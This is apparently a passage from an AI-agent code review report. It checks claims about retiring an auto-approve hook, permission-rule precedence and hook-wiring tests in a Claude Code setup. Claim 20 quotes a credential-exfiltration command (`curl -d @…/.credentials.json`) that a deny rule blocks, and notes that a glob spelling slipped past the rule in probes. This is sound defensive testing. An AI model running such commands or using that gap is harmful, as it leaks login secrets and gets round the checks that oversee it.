The first re-test says "**Obsolete in a headless run.** Deny wins for Bash (project and user tier) and for the Write and Edit tools" (`docs/working/research-2026-12-15-permission-premises-retest.md:15`), and the stored 2.1.354 rows `p1-ask-deny`, `p1-ask-deny-user` and `p4d-ask-deny` are DENIED. My run of `p1-ask-deny` on 2.1.358: `DENIED    hook=ask`. The guard still defers on that tier (`hooks/guard-trusted-writes.py:755-759`).

Command: `bash G/probes.sh`; cwd `G`; exit 0; finished 2026-12-24T21:59:04Z.

**Evidence:** `G/logs/probes.txt`; `runs/probe-rerun-2-1-354-2026-12-22/expected/retest-verdicts.tsv`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers the three versions measured (2.1.347, 2.1.348, 2.1.354); does not cover the versions between them, the interactive screen or the issue's own text." · r3: "Covers the three versions probed, 2.1.347, 2.1.348 and 2.1.354; does not establish the interactive screen or the issue's own text."

---

## Claim 20: "A Read() rule is not made to cover every shell read of the file … this rule refuses any command that names it, such as `curl -d @$HOME/.claude/.credentials.json`. It holds even when a hook says allow … a spelling without the literal name … gets past it"

**Location:** `hooks/wiring.json:46-51`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers a stand-in rule and file of the same shape; does not cover quoted or backslashed spellings of the name, which do not hold the literal text either.

Same probes as Claim 14: the `curl -d @$HOME/…` form was DENIED under an always-allow hook, and the glob form ran.

Command: `bash G/last.sh`; cwd `G`; exit 0; 2026-12-24T22:00:49Z.

**Evidence:** `G/logs/last.txt`, `hooks/wiring.json:134`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers these spellings on 2.1.358 against stand-in files with the same rule shapes; does not cover the real login file or every reader." · r3: "Covers a command that names the file, a hook `allow`, and the glob gap, on stand-in files; does not establish the rule for every spelling."

---

## Claim 21a: The new and changed test cases check what their names and comments say

**Location:** `test/link-claude-home-wiring.bats:185-243`, `test/link-claude-home-wiring.bats:304-313`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the stale-group, retirement and credentials cases against seven mutants; does not establish that a group mixing our hook with a user's is kept: with `all()` changed to `any()` in the merge, all 18 tests still pass, and no changed case claims to test that.

| Mutant | Test 9 (stale group) | Test 10 (retirement) | Test 15 (credentials) |
|---|---|---|---|
| None | ok | ok | ok |
| Deep-equality merge | fails | fails | ok |
| Merge drops the user's groups too | ok | fails | ok |
| 105c7dc8's `wiring.json`, hook file absent | ok | fails | ok |
| `UserPromptSubmit` cut to one hook | fails (its vacuity guard) | ok | ok |
| Gate unwired | ok | fails | ok |
| Credentials rule removed | ok | ok | fails |
| `any()` for `all()` | ok | ok | ok |

The fixture's Bash group has the same two commands in the same order as the last wiring that carried the hook, by the branch's own diff of `hooks/wiring.json`.

Command: `bash G/mutants.sh` (each run is `timeout 200 bats test/link-claude-home-wiring.bats`); cwd `G/new`; exit 0; 2026-12-24T21:55:53Z to 21:57:43Z.

**Evidence:** `test/link-claude-home-wiring.bats:213`: "@test \"the retired auto-approve hook leaves already-merged settings; the user's own Bash hook stays (Q-475)\" {"; `G/logs/mutants.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers that the case passes at HEAD and fails without the behaviour it names; does not cover groups that share a file with a user's hook." · r3: "Covers the stale-group, retirement and credentials-rule cases against six mutations; does not establish cover for a group that mixes our hook with the user's: with `all` changed to `any` in the merge, all 18 cases in this file still pass. No name or comment changed here claims that cover, and that line of the merge is not in this diff."

---

## Claim 21b: "the retired auto-approve hook leaves already-merged settings; the user's own Bash hook stays", and the reworded credentials comment

**Location:** `test/link-claude-home-wiring.bats:213-243`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the entry's removal, the user's hook, the gate and the guard, and the credentials case at `:304`; does not cover an entry in a mixed group.
**Legibility-target:** for-author

T1: the retirement case fails with the old wiring, with deep-equality subtraction, with a merge that drops foreign groups (`not wired exactly once: bash /user/own.sh`), and with the gate taken out of the wiring (`not wired exactly once: …live-verify-gate.sh`). The credentials case fails when the wiring lacks the `Bash` rule. The fixture's Bash group has the same two commands, in the same order, as the old wiring.

**Evidence:** `test/link-claude-home-wiring.bats:213-243`, `test/link-claude-home-wiring.bats:304-314`, `S/t1.out.txt`

**Replicate verdicts:** r1=Verified (compound) · r2=Verified · r3=Verified (compound)
**Replicate annotations:** r1: "Covers the stale-group, retirement and credentials cases against seven mutants; does not establish that a group mixing our hook with a user's is kept: with `all()` changed to `any()` in the merge, all 18 tests still pass, and no changed case claims to test that." · r3: "Covers the stale-group, retirement and credentials-rule cases against six mutations; does not establish cover for a group that mixes our hook with the user's: with `all` changed to `any` in the merge, all 18 cases in this file still pass. No name or comment changed here claims that cover, and that line of the merge is not in this diff."

---

## Claim 22: Commit messages of 71f3b57f, 5e026a41 and ba461461

**Location:** commits 71f3b57f, 5e026a41, ba461461
**Type:** Reference / Behavioral
**Verdict:** Mostly accurate
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers their statements about code, tests, corpus and size; does not check what they say of the review passes' findings and dispositions.

One figure is imprecise and already known: 5e026a41 says "about 2,010 code lines against main"; the count at that commit is 2,024 (2,008 at 71f3b57f). It cannot be edited. The rest holds: 0 of 223 start running and 16 ask again (Claim 6); 1,832 deleted lines; ba461461's 2,024. ba461461's two repairs are real: the earlier check command fails with jq exit 5 on a hook with no command, and 5e026a41's version of the retirement test fails under a `TMPDIR` named `retire-auto-approve-hook`, where HEAD's passes.

Command: `bash G/more.sh`; cwd `/tmp`, then `G/p1` and `G/new` for the bats runs; exit 0; 2026-12-24T21:58:44Z.

**Evidence:** `G/logs/more.txt`; `git diff --numstat main...COMMIT -- . ':!docs' ':!runs'`

**Replicate verdicts:** r1=Mostly accurate · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers the factual statements about code, counts and files; does not cover the known size figure in 5e026a41 ("about 2,010", really 2,024) or what the earlier passes found." · r3: "Covers the messages' figures and the changes they name, and a whole-tree search for the hook and `shfmt`; does not cover 5e026a41's known size figure, or the review outcomes the messages report."

---

## Claim 23: No live text, test or script still describes the hook, or a count of hooks, as present

**Location:** `README.md:157-163`, `guides/bare-host-hook-wiring.md:190`
**Type:** Staleness
**Verdict:** Verified
**Confidence:** High
**Verification mode:** static
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers every tracked file outside the records the brief leaves alone; does not cover `docs/roadmap.md` (`:47`, `:110`, `:348`, `:352`, `:356` still speak of the hook), which the brief leaves to the dev cycle.

A case-insensitive search for `auto-approve`, `auto_approve` and `shfmt` leaves the guide's removal note, the retirement test, one general comment in the guard that stays true, dated decision records and the roadmap (paraphrased — no quote available because the claim covers absence of matches). Counts of hooks appear only in dated decision records: 023's "eight", log row 23's "nine", and 022's note of 2026-07-30, "and wires all nine hooks by merge at container start" (`docs/decisions/022-claude-workflows-payload-in-cc-isolated.md:75`). The wiring now holds eight.

**Evidence:** `guides/bare-host-hook-wiring.md:190`: "The hook test suites cover the same ground offline: `bats test/hooks/`."; `hooks/guard-trusted-writes.py:719`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified (compound)
**Replicate annotations:** r2: "Covers README, AGENTS.md, guides, workflows, skills, scripts, hooks, the global instructions and the tests; does not cover the records the brief puts out of scope, or the roadmap and watch entries the research doc lists for the cycle." · r3: "Covers the messages' figures and the changes they name, and a whole-tree search for the hook and `shfmt`; does not cover 5e026a41's known size figure, or the review outcomes the messages report."

---

## Escalations

- `hooks/lib/wiring-merge.jq:43`: no wiring test covers a group that mixes our hook with a user's; `all` changed to `any` leaves all 18 cases passing (r1, r3; the merge program is unchanged here). Addressee: orchestrator.

## Verdict stability

24 of 27 claims got one verdict from every replicate that surfaced them. The others:

- Claim 1b: r1=Verified (compound) · r2=Unverifiable · r3=Unverifiable
- Claim 7b: r1=Mostly accurate · r2=Mostly accurate · r3=Verified (compound)
- Claim 22: r1=Mostly accurate · r2=Verified · r3=Verified

## Submitted Claims

## Claim 24: "Merging this branch's wiring into settings that main's wiring produced removes the auto-approve entry and leaves the guard, the commit gate and the `Bash(*.credentials.json*)` deny present once each."

**Submitted by:** security-reviewer
**Location:** `hooks/wiring.json:69-89`, `hooks/lib/wiring-merge.jq:40-46`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers settings as main's wiring merges them into an empty file, then merged again through this branch's `link-claude-home.sh` with jq 1.6; does not establish the result where the user added a hook to our group, the entry names another config dir or spelling, or the merge does not run, nor a container started from an image built from this commit.

The linker ran on one scratch config dir, first with main's wiring and merge program, then twice with this branch's. Counts from the captured output:

| Entry | After main's wiring | After the branch's wiring |
|---|---|---|
| `auto-approve-allowed-commands` | 1 | 0 |
| `guard-trusted-writes` | 1 | 1 |
| `live-verify-gate` | 1 | 1 |
| `Bash(*.credentials.json*)` in `permissions.deny` | 1 | 1 |
| All hook commands | 9 | 8 |

The diff of the two results shows the one removed hook entry and nothing else, the `permissions` blocks are identical, and the second branch run changed nothing (`cmp exit 0`). All 18 cases of `test/link-claude-home-wiring.bats` passed.

The merge drops each group whose every command runs from our `hooks/`, then adds the current groups:

```jq
# hooks/lib/wiring-merge.jq:40-46
    .hooks[$ev] = (((.hooks[$ev] // [])
                    | map(select(((.hooks // []) | length) > 0
                                 and ((.hooks // [])
                                      | all((.command // "")
                                            | contains($dir + "/hooks/")))
                                 | not)))
                   + $wiring.hooks[$ev])
```

(excerpt ends :46; the program continues to :69 — read)

**Evidence:** `hooks/lib/wiring-merge.jq:35-69`, `hooks/wiring.json:70-88`, `devcontainer-config/link-claude-home.sh:91-125`, `test/link-claude-home-wiring.bats:213-243`, `/tmp/claude-1000/s/408617057420/scratchpad/2026-12-24-retire-auto-approve-hook/g-sub/run.out.txt`

---

## Claim 25: "The diff changes no line of the write guard, the commit gate, `hooks/lib/`, `scripts/`, `install.sh`, `link-claude-home.sh` or `docs/constraints.md`."

**Submitted by:** security-reviewer
**Location:** branch diff (`git diff main...HEAD`)
**Type:** Configuration
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the committed content of those seven paths at HEAD against the merge base and current `main`; does not establish that other files feeding these programs are unchanged (`hooks/wiring.json` and the Dockerfile do change), nor how the programs behave on the Claude Code release the next image build installs.

`git diff --stat main...HEAD` on the seven paths printed nothing, while the same command on `hooks/wiring.json`, run as a control, printed `46 +++++` / `21 insertions(+), 25 deletions(-)`. The git object ids of all seven paths are the same at the merge base, at HEAD and at `main`; for example `hooks/guard-trusted-writes.py` is f97995d5 and `hooks/live-verify-gate.sh` is 5c04de4b in all three. `git status --short` on the paths printed nothing, so the worktree copies match HEAD too (paraphrased — no quote available because the claim covers absence of changes; the ids are in the captured output).

**Evidence:** `hooks/guard-trusted-writes.py`, `hooks/live-verify-gate.sh`, `hooks/lib/`, `scripts/`, `devcontainer-config/install.sh`, `devcontainer-config/link-claude-home.sh`, `docs/constraints.md`, `/tmp/claude-1000/s/408617057420/scratchpad/2026-12-24-retire-auto-approve-hook/g-sub/run.out.txt`

---

## Claim 26: "The deleted hook's one decision output was `allow`."

**Submitted by:** security-reviewer
**Location:** `hooks/auto-approve-allowed-commands.sh:504` at main (deleted here)
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers every line of the 1,073-line file at `main` (the same blob, f4daf863, as at the merge base), `load_rules` included, run the way the wiring ran it, with no arguments; does not establish that each `allow` was correct, how Claude Code combined it with deny and ask rules, or how Claude Code treats the non-zero exits on malformed input.

One line in the file writes a decision, and it runs only when every extracted command matched an allow rule:

```bash
# hooks/auto-approve-allowed-commands.sh:502-509 (at main)
  if $all_allowed; then
    debug "Decision: ALLOW (all commands passed)"
    echo '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"allow"}}'
  else
    debug "Decision: BLOCK (falling through to normal permission check)"
  fi

  exit 0
```

(excerpt ends :509; enclosing `main()` runs :414-510 — read)

A search for decision, input-rewrite, context and stop fields finds no other emitter: its other two hits are a header comment (`:64`) and the builtin name `"continue"` in a list (`:744`).

`load_rules` (`:368-389`), which the submitting critic had not read, writes no decision. It only fills two variables:

```bash
# hooks/auto-approve-allowed-commands.sh:383-389 (at main)
  for rec in "${records[@]}"; do
    case $rec in
      A*) add_allow_rule "${rec#A}" ;;
      E) EDIT_DENY=true ;;
    esac
  done
}
```

(excerpt starts inside `load_rules()`, :368-389 — read)

Its messages go through `debug`, which writes to stderr (`echo "[DEBUG] $*" >&2`, `:173`), and what its readers print is captured by `mapfile -d '' records < <(read_settings_rules)` (`:377`).

Exit 2, which Claude Code reads as a block, is written once, in `check_deps` (`exit 2`, `:610`). Its only caller is `parse_commands` (`:1048`), a mode that needs the argument `parse_commands`; the wiring passed none.

Eleven runs of main's copy agree. An allowed pipe printed the `allow` object. Commands under a deny rule, under an ask rule, unlisted, with a substitution, or with a syntax error printed nothing on stdout and exited 0, and so did no command, empty stdin and a broken settings file. Input that is not JSON exited 4, and `tool_input` as a string exited 5, both with nothing on stdout. This matches the header's own statement: "exit 0 on any input Claude Code sends, else 0, 4 or 5, never 2" (`:55`).

**Evidence:** `hooks/auto-approve-allowed-commands.sh:171-175`, `hooks/auto-approve-allowed-commands.sh:368-389`, `hooks/auto-approve-allowed-commands.sh:414-510`, `hooks/auto-approve-allowed-commands.sh:602-612`, `hooks/auto-approve-allowed-commands.sh:1019-1073` (all at main), `/tmp/claude-1000/s/408617057420/scratchpad/2026-12-24-retire-auto-approve-hook/g-sub/run.out.txt`

---

## Claims Requiring Attention

### Incorrect
None.

### Stale
None.

### Mostly Accurate
None.

### Unverifiable
None.

## Goal-Alignment Note

- **Success criterion:** a report at docs/reviews/code-fact-check-submitted-claims-2026-12-24-retire-auto-approve-hook.md with a `## Submitted Claims` section holding one verdict per claim, each naming its submitting critic.
- **Answered:** all three claims, numbered 24 to 26, each Verified by execution; the security review's open point on claim 26 (`load_rules` not read) is closed.
- **Out of scope:** any claim not submitted, the image build, and settings the user has edited by hand.
- **Escalate:** nothing.
